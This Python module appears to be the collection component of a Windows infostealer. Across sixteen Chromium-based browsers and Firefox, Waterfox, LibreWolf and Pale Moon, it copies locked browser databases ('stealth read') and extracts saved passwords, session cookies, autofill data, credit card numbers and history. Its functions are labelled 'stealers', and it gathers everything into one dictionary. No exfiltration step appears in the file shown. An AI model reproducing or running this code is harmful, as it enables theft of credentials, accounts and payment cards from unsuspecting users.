import os
import re
import json
import shutil
import sqlite3
import tempfile
from pathlib import Path
from typing import Iterator

from core.crypto import (
    chrome_master_key, chrome_decrypt_value, firefox_decrypt_logins,
)

# ---------- Chromium discovery ----------
_CHROMIUM_FORKS = {
    "chrome":   ("LOCALAPPDATA", r"Google\Chrome\User Data"),
    "edge":     ("LOCALAPPDATA", r"Microsoft\Edge\User Data"),
    "brave":    ("LOCALAPPDATA", r"BraveSoftware\Brave-Browser\User Data"),
    "opera":    ("APPDATA",      r"Opera Software\Opera Stable"),
    "opera_gx": ("APPDATA",      r"Opera Software\Opera GX Stable"),
    "yandex":   ("LOCALAPPDATA", r"Yandex\YandexBrowser\User Data"),
    "vivaldi":  ("LOCALAPPDATA", r"Vivaldi\User Data"),
    "thorium":  ("LOCALAPPDATA", r"Thorium\User Data"),
    "slimjet":  ("LOCALAPPDATA", r"Slimjet\User Data"),
    "avast":    ("LOCALAPPDATA", r"AVAST Software\Browser\User Data"),
    "avg":      ("LOCALAPPDATA", r"AVG Technologies\AVG Browser\User Data"),
    "ccleaner": ("LOCALAPPDATA", r"CCleaner\CCleaner Browser\User Data"),
    "epic":     ("LOCALAPPDATA", r"Epic Privacy Browser\User Data"),
    "iridium":  ("LOCALAPPDATA", r"Iridium\User Data"),
    "kometa":   ("LOCALAPPDATA", r"Kometa\User Data"),
    "uran":     ("LOCALAPPDATA", r"Uran\User Data"),
}

def iter_chromium() -> Iterator[tuple[str, Path]]:
    """yield (fork_name, profile_root)"""
    for name, (env, sub) in _CHROMIUM_FORKS.items():
        base = os.getenv(env)
        if not base:
            continue
        root = Path(base) / sub
        if root.exists():
            yield name, root

def _profiles(root: Path) -> list[Path]:
    """Default, Profile 1..N, plus everything with Login Data"""
    out = []
    for p in root.iterdir():
        if not p.is_dir():
            continue
        if (p / "Login Data").exists() or (p / "Cookies").exists() or (p / "History").exists():
            out.append(p)
    return out

# ---------- SQLite stealth read ----------
def _stealth_read(src: Path) -> Path:
    """
    Copy locked SQLite (browser running) into a temp file.
    WAL/SHM copied too if present — otherwise recent rows are lost.
    """
    tmp_dir = Path(tempfile.mkdtemp(prefix="pdr_"))
    dst = tmp_dir / src.name
    shutil.copy2(src, dst)
    for suffix in ("-wal", "-shm"):
        side = src.with_name(src.name + suffix)
        if side.exists():
            shutil.copy2(side, tmp_dir / (src.name + suffix))
    return dst

def _query(db: Path, sql: str) -> list[tuple]:
    try:
        con = sqlite3.connect(f"file:{db}?mode=ro", uri=True, timeout=5)
    except sqlite3.OperationalError:
        return []
    try:
        cur = con.cursor()
        cur.execute(sql)
        return cur.fetchall()
    except sqlite3.DatabaseError:
        return []
    finally:
        con.close()

# ---------- Per-table stealers ----------
def _chromium_logins(profile: Path, master_key: bytes) -> list[dict]:
    src = profile / "Login Data"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(db, "SELECT origin_url, username_value, password_value FROM logins")
    out = []
    for url, user, enc in rows:
        if not user and not enc:
            continue
        out.append({
            "url": url,
            "username": user or "",
            "password": chrome_decrypt_value(enc or b"", master_key),
        })
    shutil.rmtree(db.parent, ignore_errors=True)
    return out

def _chromium_cookies(profile: Path, master_key: bytes) -> list[dict]:
    src = profile / "Cookies"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(db, "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies")
    out = []
    for host, name, enc, path, exp in rows:
        out.append({
            "host": host,
            "name": name,
            "value": chrome_decrypt_value(enc or b"", master_key),
            "path": path,
            "expires": exp,
        })
    shutil.rmtree(db.parent, ignore_errors=True)
    return out

def _chromium_autofill(profile: Path) -> list[dict]:
    src = profile / "Web Data"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(db, "SELECT name, value, count FROM autofill")
    shutil.rmtree(db.parent, ignore_errors=True)
    return [{"name": n, "value": v, "count": c} for n, v, c in rows]

def _chromium_cards(profile: Path, master_key: bytes) -> list[dict]:
    src = profile / "Web Data"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(
        db,
        "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards",
    )
    out = []
    for name, mm, yy, enc in rows:
        out.append({
            "holder": name or "",
            "exp": f"{mm:02d}/{yy}" if mm and yy else "",
            "number": chrome_decrypt_value(enc or b"", master_key),
        })
    shutil.rmtree(db.parent, ignore_errors=True)
    return out

def _chromium_history(profile: Path) -> list[dict]:
    src = profile / "History"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(
        db,
        "SELECT url, title, visit_count, last_visit_time FROM urls "
        "ORDER BY last_visit_time DESC LIMIT 1000",
    )
    shutil.rmtree(db.parent, ignore_errors=True)
    return [{"url": u, "title": t, "visits": v, "ts": ts} for u, t, v, ts in rows]

# ---------- Firefox ----------
def iter_firefox() -> Iterator[tuple[str, Path]]:
    roaming = os.getenv("APPDATA")
    if not roaming:
        return
    base = Path(roaming) / "Mozilla" / "Firefox" / "Profiles"
    if base.exists():
        for prof in base.iterdir():
            if prof.is_dir() and (prof / "logins.json").exists():
                yield "firefox", prof
    # Waterfox / LibreWolf / Pale Moon share layout
    for name, sub in (
        ("waterfox",   r"Waterfox\Profiles"),
        ("librewolf",  r"librewolf\Profiles"),
        ("palemoon",   r"Moonchild Productions\Pale Moon\Profiles"),
    ):
        root = Path(roaming) / sub
        if root.exists():
            for prof in root.iterdir():
                if prof.is_dir():
                    yield name, prof

def _firefox_cookies(profile: Path) -> list[dict]:
    src = profile / "cookies.sqlite"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(db, "SELECT host, name, value, path, expiry FROM moz_cookies")
    shutil.rmtree(db.parent, ignore_errors=True)
    return [{"host": h, "name": n, "value": v, "path": p, "expires": e} for h, n, v, p, e in rows]

def _firefox_history(profile: Path) -> list[dict]:
    src = profile / "places.sqlite"
    if not src.exists():
        return []
    db = _stealth_read(src)
    rows = _query(
        db,
        "SELECT url, title, visit_count, last_visit_date FROM moz_places "
        "WHERE last_visit_date IS NOT NULL ORDER BY last_visit_date DESC LIMIT 1000",
    )
    shutil.rmtree(db.parent, ignore_errors=True)
    return [{"url": u, "title": t, "visits": v, "ts": ts} for u, t, v, ts in rows]

# ---------- Aggregate ----------
def collect() -> dict:
    """
    Parallel-friendly container. Returns dict:
      {
        "chromium": {fork: {profile_name: {logins, cookies, autofill, cards, history}}},
        "firefox":  {fork: {profile_name: {logins, cookies, history}}}
      }
    """
    result = {"chromium": {}, "firefox": {}}

    for fork, root in iter_chromium():
        local_state = root / "Local State"
        try:
            mk = chrome_master_key(str(local_state)) if local_state.exists() else b""
        except Exception:
            mk = b""
        profiles = {}
        for prof in _profiles(root):
            profiles[prof.name] = {
                "logins":   _chromium_logins(prof, mk),
                "cookies":  _chromium_cookies(prof, mk),
                "autofill": _chromium_autofill(prof),
                "cards":    _chromium_cards(prof, mk),
                "history":  _chromium_history(prof),
            }
        result["chromium"][fork] = profiles

    for fork, prof in iter_firefox():
        try:
            logins = firefox_decrypt_logins(str(prof))
        except Exception:
            logins = []
        result["firefox"].setdefault(fork, {})[prof.name] = {
            "logins": logins,
            "cookies": _firefox_cookies(prof),
            "history": _firefox_history(prof),
        }

    return result
